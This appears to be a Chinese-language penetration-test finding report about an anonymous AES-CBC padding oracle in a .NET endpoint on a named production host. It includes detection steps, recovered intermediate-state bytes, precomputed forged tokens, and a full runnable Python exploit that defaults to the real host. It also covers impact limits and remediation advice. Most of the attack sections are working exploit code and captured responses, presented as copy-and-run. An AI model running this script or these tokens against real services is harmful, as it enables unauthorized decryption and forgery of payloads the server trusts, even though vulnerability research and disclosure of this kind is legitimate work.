# .NET /slmt/v2/RecordSlmtExecution：匿名 CBC padding oracle（已武器化到「伪造多段明文越过解析层」）

> 本条合并 finding 3843（五态阶梯，oracle 前置，medium）、finding 4124（武器化：免密钥构造，high）
> 与 finding 4141（本轮二次武器化：伪造多段明文被 .NET `Int32.Parse` 真实消费并越过解析层，high）。
> 只做检测/定性 → 看 §5 五态阶梯；要利用 → §6（单块构造）→ §6.7（多段明文伪造）。

---

## 1. 一句话原理

```
token = base64( IV(16B) || AES-CBC/PKCS7 密文 )
```

服务端解密后把明文字符串拼进 `The input string '<明文>' was not in a correct format.` 抛回客户端。于是：

1. 遍历 IV 最后一个字节可找到唯一使 PKCS7 padding 合法的值（实测第 82 发，期望约 128 发、上限 256）；
2. 该发不再回 43B「Padding is invalid」，而是 FormatException 档，**内含整段解密明文**；
3. CBC 有 `P[i] = D[i] ⊕ IV[i]`，读到明文即可一次算出整块 `D`；
4. 之后纯离线：`IV[i] = D[i] ⊕ target[i]`，末字节按 padding 规则处理，单发即构造成功。

即 **免密钥解密任意自备密文 + 免密钥构造任意指定位值的合法密文**，且 / 明文由错误消息直接吐出，门槛远低于经典 Vaudenay。

---

## 2. 前置条件

- 服务端为 .NET / ASP.NET Core，异常未统一包装（`FormatException` / `CryptographicException` / `ArgumentNullException` 英文原文直出）。
- 端点对未认证请求不设身份门，或身份门在解密之后（本例零账号 / 零 Cookie / 无 token 可达）。
- 客户端 bundle 内无 crypto 实现（本例 `encryptedText`=0、`CryptoJS`/`sm-crypto`/`jsencrypt`/`createCipheriv`/`atob` 全 0）⇒ 密钥与加密都在另一个「token 铸造方」服务上，前端只透传。
- **必须直连**：`requests.Session().trust_env = False` 或 `curl --noproxy '*'`。该 host 族经平台录制代理会 TLS EOF / 连接重置，是最常见假阴性来源。
- 串行 ≥1.25s/发；单端点总探测控制在百发量级；matchId 等业务字段一律用合成值。

---

## 3. 请求模板

```http
POST /slmt/v2/RecordSlmtExecution HTTP/1.1
Host: <host>
Content-Type: application/json
Accept: application/json, text/plain, */*

{"token":"<base64(IV16||ciphertext)>","matchId":"999999999","slmtAction":1,"pageIndex":0,"duringSeconds":0}
```

- `token` 是唯一驱动字段：非空 ⇒ 进入 base64→IV→子串→解密链；空/null ⇒ `ArgumentNullException`（`Parameter 'encryptedText'`）。
- 其余字段不参与解密前置校验，固定合成值即可做单变量差分。
- 前端真实来源是 `URLSearchParams.get("token").replace(/ /g,"+")` —— 这个 `replace(/ /g,"+")` 是「token 由另一服务铸造、base64 的 `+` 被 URL 解码吃成空格」的强指纹。

---

## 4. 先测基线（同一会话内，别跨环境抄字节数）

```http
token = base64(IV16 || 随机CT16)
→ 期望 400 + 正文「Padding is invalid and cannot be removed.」
```

⚠️ 响应字节数随客户端 JSON 序列化格式变化：同一实现两次观测分别为 41B 与 43B（差 +2B 来自外层 JSON 双引号），对应 FormatException 档 85B / 84B 等。**判据永远用「同一脚本、同一序列化方式下的相对档位」**，不要跨工具抄死 41/43/85。

---

## 5. 五态阶梯（检测用）

| 档 | token 取值 | 状态/载荷 | 响应原文（.NET 框架原文） | 证明 |
|---|---|---|---|---|
| P1 | 非 base64（如 `qa_placeholder`） | 400 / 约 167–169B | `The input is not a valid Base-64 string as it contains a non-base 64 character...` | `Convert.FromBase64String` 确实执行 |
| Q1 | `base64(15 字节)`（非块对齐） | 400 / 约 86B | `Specified initialization vector (IV) does not match the block size for this algorithm.` | 前段被当作 IV 实例化 |
| Q2 | `base64(00×16)`（恰好 1 块） | 400 / 约 48–50B | `The input string '' was not in a correct format.` | IV 长度通过，末段为空 |
| R1 | `base64(随机16‖随机16)` | 400 / 基线长度（41/43B） | `Padding is invalid and cannot be removed.` | **AES 解密变换完整执行完毕** |
| P2 | `""` | 400 / 约 49B | `Value cannot be null. (Parameter 'encryptedText')` | 驱动键就是 token |

判据（三条同时满足）：三档以上互异且均为框架原文；`Padding is invalid` 档换全新随机密文复测字节同形；`token=""` 落另一档。

---

## 6. 武器化复现 A：单块免密钥构造（照抄可跑）

### 6.1 准备

```python
IV0 = bytes.fromhex("762918bfe13a778dfab1c5a95a5f530a")  # 任意固定 IV
CT0 = os.urandom(16)                                    # 只用自备随机密文，不碰真实业务
EXTRA = {"matchId":"999999999","slmtAction":1,"pageIndex":0,"duringSeconds":0}
```

### 6.2 翻档：只遍历 IV[15]

```python
for v in range(256):
    iv = bytearray(IV0); iv[15] = v
    r = post(token=b64(bytes(iv)+CT0))
    if not (r.status_code == 400 and "Padding is invalid" in r.text):
        HIT = (bytes(iv), v, r); break
```

实测：`v=0x00..0x50`（81 发）全 400/基线档；`v=0x51`（第 82 发）→ 400/85B：`{"msg":"The input string '....P' was not in a correct format."}`。复测 3/3 同形；`0x50`/`0x52` 均回落基线档 ⇒ 命中唯一。由 `P[15]=D[15]⊕IV[15]=0x01` 得 `D[15]=0x50`。

### 6.3 证明回显的是真实明文（不是 IV 回显）

构造 2 字节 PKCS7：`IV[14]=0x01`、`IV[15]=0x52`（`P[14]=P[15]=0x02`）：对照组（仅 `IV[15]=0x52`、`IV[14]=0x53`）→ 基线档；实验组 → 400/84B，回显末尾两字节被剥离、末字符 `U+00CA`，≠ IV 末两字节 ⇒ 回显是服务端真实解密明文并按 PKCS7 去填充。

### 6.4 单字节线性控制

| 改动 | 回显变化 | 结论 |
|---|---|---|
| `IV[14] ^= 0x01` / `^= 0x02` | `'P'`→`'Q'`→`'R'` | `D[14]=0x03`，线性 |
| `IV[11] ^= 0x01` | `'\'`(0x5C) → `']'`(0x5D) | `D[11]=0xF5` |
| `IV[6] ^= 0x01` | `'='`(0x3D) → `'<'`(0x3C) | `D[6]=0x4A` |

### 6.5 免密钥构造（决定性一发）

```python
iv = bytearray(IV0)
iv[6]  = 0x4A ^ ord('A')
iv[11] = 0xF5 ^ ord('X')
iv[14] = 0x03 ^ ord('5')
iv[15] = 0x50 ^ 0x01   # P[15]=0x01
post(token=b64(bytes(iv) + CT0))
```

实测 400/84B，回显第 6/11/14 位同时为 `'A'/'X'/'5'`；另构造 `'1'/'9'/'2'/'3'/'_'/'7'` 均按预期出现。

### 6.6 环境边界

同 IV/CT 打 `https://wsstaging.wx7777.com/slmt/v2/RecordSlmtExecution` → 400/基线档「Padding is invalid」⇒ staging 使用不同 AES 密钥，是独立实例。**结论仅限 prod 实例，禁止跨环境套用。**

---

## 6.7 武器化复现 B：整块已知 D 后伪造多段明文，越过 .NET 解析层（finding 4141，决定性）

一旦拿到完整 16 字节 `D`（一次 padding 命中即得整块），后续全部离线，一次发包可让服务端解出**任意 ≤15 字节明文**：

```
iv = D XOR (P || PKCS7pad(P))     # CT 完全不变，只换 IV
```

本轮实测参数（同一目标，prod）：

```
CT0 = ac992e77487f7e83319f521545661049
D   = 87 08 3b dd 67 64 a2 a4 87 bc e5 99 d5 03 50
```

（自校验：用历史命中 IV `762918bfe13a778dfab1c5a95a5f5351` 与 D 反算基线明文 `f1eb9b02374c3da7b2ca0b5cc38a50`，16/16 字节一致 ⇒ D 正确，0 发包即可复算全部 token。）

请求体其余字段固定 `matchId=999999999, slmtAction=1, pageIndex=0, duringSeconds=0`。

| # | 伪造明文 P | token（base64(IV‖CT)） | 实测响应 | 说明 |
|---|---|---|---|---|
| 1 | `999999999:1` | `vvu6hO9PcxNxQf/wnNAGVayZLndIf36DMZ9SFUVmEEk=` | 400 / 44B `"Index was outside the bounds of the array."` | 冒号分割生效，代码至少索引 parts[0..2] |
| 2 | `999999999:1:1` | `vvu6hO9PcxNxQf/PqNYAU6yZLndIf36DMZ9SFUVmEEk=` | **200 / 0B**（content-length: 0） | 3 段起进入正常档 |
| 3 | `99999999x:1:1` | `vvu6hO9PcxMwQf/PqNYAU6yZLndIf36DMZ9SFUVmEEk=` | 400 / 59B `"The input string '99999999x' was not in a correct format."` | **回显我方伪造明文原文**；段1 被 `Int32.Parse` 真实消费 |
| 4 | `2147483648:1:1` | `tfO3iuJOeRx8Q/TEo+QBUqyZLndIf36DMZ9SFUVmEEk=` | 400 / 55B `"Value was either too large or too small for an Int32."` | 段1 位宽 = int32 |
| 5 | `1:1:1` | `tviyh+d9QSFDcMX+kt4IW6yZLndIf36DMZ9SFUVmEEk=` | 200 / 0B | 段1=1 与 999999999 同档 |
| 6 | `0:1:1` | `t/iyh+d9QSFDcMX+kt4IW6yZLndIf36DMZ9SFUVmEEk=` | 200 / 0B | 无业务值域校验 |
| 7 | `1:1:1:1:1`（5 段） | — | 200 / 0B | 段数无上限校验 |

补充档位：4 段 `999999999:1:0:0` / `999999999:1:1:1` / `999999999:3:0:0` 全部 200/0B；段2/段3 非数字零梯度（200/0B）。

**这一档的意义**：不再只是「自备密文解密自己」，而是**服务端解出我方指定明文并把它当业务数据真实消费**（`Int32.Parse` 报错原文里回显的就是我方明文），也就是可伪造服务端信任并解析通过的密文载荷。

**阴性/阳性对照（排除统一拦截层伪造 200）**：同一会话内 400 与 200 可被单变量输入精确切换；所有 400 均 `content-type: application/json` 且原文回读我方明文，所有 200 均 `content-length: 0`、无 Content-Type；<3 段稳定 400/44B（已排除「无条件空 200」）。

**离线自校验（0 发包）**：以 D 与同一 CT 按 `iv = D XOR PKCS7pad(P)` 重算上述 5 条明文，生成的 token 5/5 与历史实测命中值逐字节一致 ⇒ 伪造原语可离线稳定复现，无需重新扫 IV。

---

## 7. 可运行脚本（翻档 → 取 D → 构造单块明文）

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""slmt_oracle_prepared.py — 仅限授权测试
用法: python3 slmt_oracle_prepared.py https://<host> /slmt/v2/RecordSlmtExecution
"""
import base64, json, os, sys, time
import requests, urllib3
urllib3.disable_warnings()

URL = (sys.argv[1].rstrip("/") if len(sys.argv) > 1 else "https://ws.wx7777.com") \
      + (sys.argv[2] if len(sys.argv) > 2 else "/slmt/v2/RecordSlmtExecution")
EXTRA = {"matchId": "999999999", "slmtAction": 1, "pageIndex": 0, "duringSeconds": 0}
S = requests.Session(); S.trust_env = False; S.verify = False
HDR = {"Content-Type": "application/json"}

def send(iv: bytes, ct: bytes):
    body = {"token": base64.b64encode(iv + ct).decode(), **EXTRA}
    r = S.post(URL, headers=HDR, json=body, timeout=20)
    time.sleep(1.3)
    return r

def pad_ok(r):
    # 同一次运行内先测基线：400 + "Padding is invalid" = 失败；其它档 = 通过
    return not (r.status_code == 400 and "Padding is invalid" in r.text)

def plain_of(r):
    a = r.text.find("The input string '")
    if a < 0: return None
    a += len("The input string '")
    b = r.text.rfind("' was not in a correct format")
    return r.text[a:b] if b > a else None

def main():
    IV0 = bytes.fromhex("762918bfe13a778dfab1c5a95a5f530a")
    CT0 = os.urandom(16)
    r = send(IV0, CT0)
    print("[base] %s %dB %r" % (r.status_code, len(r.content), r.text[:70]))

    hit = None
    for v in range(256):
        iv = bytearray(IV0); iv[15] = v
        r = send(bytes(iv), CT0)
        if pad_ok(r):
            hit = (bytes(iv), v, plain_of(r), r); break
    if not hit:
        print("no padding hit"); return
    iv_hit, v_hit, pt, r = hit
    print("[hit ] iv15=0x%02x %dB pt=%r" % (v_hit, len(r.content), pt))

    pb = (pt or "").encode("latin-1", "replace")
    D = bytearray(16)
    for i, ch in enumerate(pb[:15]):
        D[i] = ch ^ iv_hit[i]
    D[15] = v_hit ^ 0x01
    print("[D   ]", D.hex())

    target = b"ARTEX-ORACLE-V2"          # <=15 字节
    iv2 = bytearray(16)
    for i, ch in enumerate(target):
        iv2[i] = D[i] ^ ch
    for i in range(len(target), 15):
        iv2[i] = D[i]
    iv2[15] = D[15] ^ 0x01
    r = send(bytes(iv2), CT0)
    print("[forge] %s %dB %r" % (r.status_code, len(r.content), plain_of(r)))

if __name__ == "__main__":
    main()
```

> 编码提示：回显明文按服务端解码口径还原。若 `plain_of()` 出现非 1:1 的 UTF-8 多字节，先用 6.4 的单字节差分对齐一个已知字符，再按实际字节校准 `D`。

---

## 8. 判据与证伪

**成立判据**
1. 遍历 IV 末字节出现**唯一** padding 通过档（响应从基线档翻为 FormatException 档），重复 3/3 同形，相邻值均回落；
2. 2 字节 padding 构造档末字符 ≠ IV 末两字节 ⇒ 回显是真实明文；
3. 单字节改 IV ⇒ 明文对应字符按 XOR 线性变化；
4. 按 D 重算 IV 的单发构造，回显出现指定字符；
5. （多段档）段数与段类型的改变可让状态码在 400/200 之间精确切换，且 400 原文里出现我方伪造明文。

**证伪条件（任一命中说明判断错）**
- 命中值复测回落基线档；
- 2 字节档回显末两字节正好等于 IV 末两字节（那是 IV 回显）；
- 三位置联合构造后回显未出现 `'A'/'X'/'5'`；
- 16B 随机 base64 直接回 padding 失败之外的档 ⇒ `IV||ct` 布局判断错；
- 任意伪造明文都恒回同一档（说明明文没被解析层消费）。

---

## 9. 常见失败原因（按频率）

1. **走了代理** → TLS EOF / 连接重置 / 响应被改写，全阴性。先 `trust_env=False` / `--noproxy '*'` 再谈结论。
2. **只发一发随机密文看到 400 就判死** → 必须做 IV 末字节遍历，翻档才是 oracle。
3. **跨环境抄死字节数**（41B vs 43B）→ 以同一会话基线为锚，只比较相对档位。
4. **键名/字段错**：发 `encryptedText` 之类猜测键且不给 `token` 非空值 → 恒回 null 兜底，像「早于解密层」。
5. **token 的 `+` 被 URL 解码成空格**：前端用 `replace(/ /g,"+")` 处理；自己构造时直接放 JSON 字符串即可，不要走 query。
6. **在 staging 上复现 prod 结论**：两边密钥不同，必须各自测。
7. **请求太快** → 限流/封禁；串行 ≥1.25s。
8. **用真实 matchId 做探测** → 可能污染真实业务数据；固定合成值 999999999。

---

## 10. 影响边界（诚实口径）

**成立**
- 零凭据匿名客户端提供的任意密文被逐字节送入服务端对称解密例程；
- 免密钥**解密任意自备密文**（明文由异常消息回显）；
- 免密钥**构造任意指定位值明文的合法密文**（首块精确控制，后续块同法可扩展）；
- 伪造明文被 .NET 代码真实消费：`Int32.Parse` 类型/位宽/冒号分割契约均可在线探明，3 段起服务端返回 200/0B 正常档；
- 泄露算法族/块大小/IV 位置/padding 方案/信封布局/内部异常类型。

**未成立（不要写进报告夸大）**
- 未取得任何真实业务 token，未解密任何真实赛事/业务数据，未获得会话或凭据，未使任何写业务生效；
- 200/0B 档未观测到任何业务副作用（不建单、无 id 回吐、无状态变更、无后续会话）；
- 本轮补充的封板结论：token 铸造方（`api` / `apistaging.wx7777.com`）按**连接层源 IP** 判白名单 —— `POST /login`（vendor_id/vendor_member_id）恒回 `403 A003` 并在正文回显 `Your IP: <出口IP>`；`/sports/v1/GetEventsByStreamingWidget` 在 api / apistaging / api-widget 三域恒 `401 A001`、api-2 为 `404 default backend` ⇒ **无法取得一份真实合法密文，oracle 无下游可利用面，不可升级为数据读取或权限获取**。
- 密钥仍在服务端；能做的是「对自备密文解密 + 构造自备密文 + 让解析层消费伪造明文」。

**定级**：high。oracle 已完整武器化且伪造明文可越过解密层与 .NET 解析层，但未触达真实业务数据、无业务副作用，故不按 critical。

---

## 11. 修复建议

1. 统一异常包装：对外只返回通用错误码，禁止把 `FormatException` / `CryptographicException` 原文（含解密明文）回吐客户端。
2. `token` 增加完整性保护：用 AES-GCM 等 AEAD，或 HMAC-SHA256 先验签再解密，使验证者无法仅凭 IV 改写明文。
3. IV 不得由客户端控制（应由服务端随密文生成并纳入认证范围），并校验密文来源与业务主体绑定。
4. 解密前完成鉴权，避免匿名者把任意字节送入解密例程。

---

## 12. 产物与溯源

- task#246 / finding_id=3843：`/root/artex/data/tasks/246/i138121/`（s1~s4 .json、CONTRACT_RecordSlmtExecution.md）
- task#246 / finding_id=4124：`/root/artex/data/tasks/246/i147882/`（`iv0.bin`/`ct0.bin`、`s1_sweep.py|log|jsonl` 82 发翻档、`s2_verify.jsonl`、`s3_echo.py`、`s4b_control.jsonl`、`s5_twobyte.jsonl`、`s6_forge.py`、`s7_pos6.jsonl`、`stageA.jsonl`）
- task#246 / finding_id=4141（本轮）：`/root/artex/data/tasks/246/i148526/`（`D.bin`、`s4_struct.jsonl`、`s5_fields.json`、`s6_semantics.json`、`s7_final.json`、`s8_close.json`，含 iv/token/status/content_hex/响应头，可直接逐字节复算）
- 流量绑定说明：全部发包由 python requests 直连（`trust_env=False`）发出、未经录制代理，`traffic_search(host=ws.wx7777.com)` 与 `body_contains=RecordSlmtExecution` 均无匹配，故无 traffic_refs。